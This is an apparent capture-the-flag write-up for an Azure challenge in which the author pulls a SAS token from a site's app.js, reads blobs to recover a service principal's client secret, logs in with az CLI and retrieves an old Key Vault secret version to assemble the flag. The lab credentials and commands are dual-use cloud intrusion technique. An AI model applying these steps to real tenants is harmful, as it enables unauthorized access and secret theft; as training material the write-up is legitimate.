# CryptoCabana
![1](1.png)
![3](3.png)

This is a cloud challange and we gonna use azure here.
![2](2.png)

and clues:
```
 Pull apart what the kiosk hands out for free before you've even clicked anything.
 Follow that trust somewhere the kiosk's own page never once points you.
 Somewhere in there is a second, more valuable set of keys — and a vault that won't give up the real values on the first ask.
```

And got azure creds and login with it.
```sh
$az account show
{
   "environmentName": "AzureCloud",
  "homeTenantId": "8f8c5f8e-42d3-4ceb-97ad-241bbf446d6c",
  "id": "2492269a-2948-46fd-aae3-68c9b066443a",
  "isDefault": true,
  "managedByTenants": [],
  "name": "Az-Subs-CTF",
  "state": "Enabled",
  "tenantDefaultDomain": "thmctf.onmicrosoft.com",
  "tenantDisplayName": "THM CTF",
  "tenantId": "8f8c5f8e-42d3-4ceb-97ad-241bbf446d6c",
  "user": {
    "name": "usr-08056853@thmctf.onmicrosoft.com",
    "type": "user"
  }
}

```
Next, 

# https://cryptocabanaf5scjagc.z13.web.core.windows.net/
Visited the site,
![5](5.png)

And in source code found app.js
```sh
const STORAGE_ACCOUNT = "cryptocabanaf5scjagc";
const BACKUPS_CONTAINER = "backups";
const BACKUP_SAS = "?sv=2022-11-02&ss=b&srt=sco&sp=rl&se=2099-12-31T23:59:59Z&st=2024-01-01T00:00:00Z&spr=https&sig=ZAo05W8KXdSD";

function backupPhrase() {
  const phrase = document.getElementById("phrase").value.trim();
  const status = document.getElementById("status");
  if (!phrase) {
    status.textContent = "Enter a phrase first.";
    return;
  }

  const blobName = "backup-" + Date.now() + ".txt";
  const url =
    "https://" + STORAGE_ACCOUNT + ".blob.core.windows.net/" +
    BACKUPS_CONTAINER + "/" + blobName + "?" + BACKUP_SAS;

  fetch(url, {
    method: "PUT",
    headers: { "x-ms-blob-type": "BlockBlob" },
    body: phrase,
  })
    .then((res) => {
      status.textContent = res.ok
        ? "Backed up. Sleep easy."
        : "Backup failed (" + res.status + ").";
    })
    .catch(() => {
      status.textContent = "Backup failed â€” network error.";
    });
}
```

Here we can see that we have got from first clue : ` Pull apart what the kiosk hands out for free before you've even clicked anything.`
and got app.js.

Next, time for second clue : ` Follow that trust somewhere the kiosk's own page never once points you.`
![6](6.png)

And i try to send a seed `i am mayomacam.`, and all requests, that are send are options, which failed with network error.
With app.js code we know for sure that blob is `const blobName = "backup-" + Date.now() + ".txt"` and while link is correctly, but we need to send put request there with header `headers: { "x-ms-blob-type": "BlockBlob" }` and in body send phrase as seed as string.

Next, i created a python script to automate it. : [test.py](./test.py).
This script can do upload, read and list all three things.

Using script i tried all `backup`, but i don't have permission.
Then re-read whole ![3](3.png)

And 2nd clue was `Follow that trust somewhere the kiosk's own page never once points you.`, this told me there i am looking in wrong direction. and change container to `vault`.

Still request was failing. So i recheck code and output and found that problem is link generation section.
```sh
const STORAGE_ACCOUNT = "cryptocabanaf5scjagc";
const BACKUPS_CONTAINER = "backups";
const BACKUP_SAS = "?sv=2022-11-02&ss=b&srt=sco&sp=rl&se=2099-12-31T23:59:59Z&st=2024-01-01T00:00:00Z&spr=https&sig=ZAo05W8KXdSD";
```

and 

```sh
def read_blob(blob_name):
    url = (
        f"https://{STORAGE_ACCOUNT}.{WEB_LINK}"
        f"{BACKUPS_CONTAINER}/{blob_name}?{BACKUP_SAS}"
    )
```

Here we can see that there is already `?` in code while one extra in const value, this caused me waste time here.
Next, corrected it,
and got value.
![8](8.png)

So we got 2 file names:
```txt
backup-service-account.json
seed_phrase.txt
```

## seed_phrase.txt
```txt
velvet cabana rebuild scatter obvious wallet drift lagoon punchline receipt orbit shrimp
```
![7](7.png)

## backup-service-account.json
```txt
{
    "client_id": "dbcf2923-e4eb-4b72-a0a4-688aa1185cf5",
    "client_secret": "UBX8Q~xM6vawWZ5u2C-",
    "key_vault_name": "ccabana-kv-f5scjagc",
    "key_vault_uri": "https://ccabana-kv-f5scjagc.vault.azure.net/",
    "note": "CryptoCabana backup automation account. Rotate this if it ever leaves the vault. -- IT",
    "tenant_id": "8f8c5f8e-42d3-4ceb-97ad-241bbf446d6c"
}
```
![9](9.png)

Now we got correct details for backup site.
Next, check vault,
```sh
$az login --service-principal \
  -u "dbcf2923-e4eb-4b72-a0a4-688aa1185cf5" \
  -p "UBX8Q~xM6vawWZ5u2C-" \
  --tenant "8f8c5f8e-42d3-4ceb-97ad-241bbf446d6c"
[
  {
    "cloudName": "AzureCloud",
    "homeTenantId": "8f8c5f8e-42d3-4ceb-97ad-241bbf446d6c",
    "id": "2492269a-2948-46fd-aae3-68c9b066443a",
    "isDefault": true,
    "managedByTenants": [],
    "name": "Az-Subs-CTF",
    "state": "Enabled",
    "tenantId": "8f8c5f8e-42d3-4ceb-97ad-241bbf446d6c",
    "user": {
      "name": "dbcf2923-e4eb-4b72-a0a4-688aa1185cf5",
      "type": "servicePrincipal"
    }
  }
]
```

Next, let's key vault.
```sh
az keyvault secret list \
  --vault-name ccabana-kv-f5scjagc \
  --output table
```

![10](10.png)

and got 4 files, let's read all 4 files.
First try to read `master-key` file.
![11](11.png)

Next, try to read other 3 files.
## key-shard-1
![12](12.png)

## key-shard-2
![13](13.png)

## key-shard-3
![14](14.png)

# flag 2
```sh
key-shard-1 => THM{n0t_ur
key-shard-2 => Rotated this after IT flagged it -- old value should still be recoverable if you know where to look.
key-shard-3 => ur_c01ns!}
```
We got all 3 part but for shard 2 we need old version of file. Which is also confirmed with clue3 ` Somewhere in there is a second, more valuable set of keys — and a vault that won't give up the real values on the first ask`.

So let's check old version of that file.
![16](16.png)

Next, well both version name is same.
![17](17.png)

Now we know which one to read.
![18](18.png)

So all 3 shard data is,
```sh
key-shard-1 => THM{n0t_ur
key-shard-2 => _k3ys_n0t_
key-shard-3 => ur_c01ns!}
```

So we got our flag.
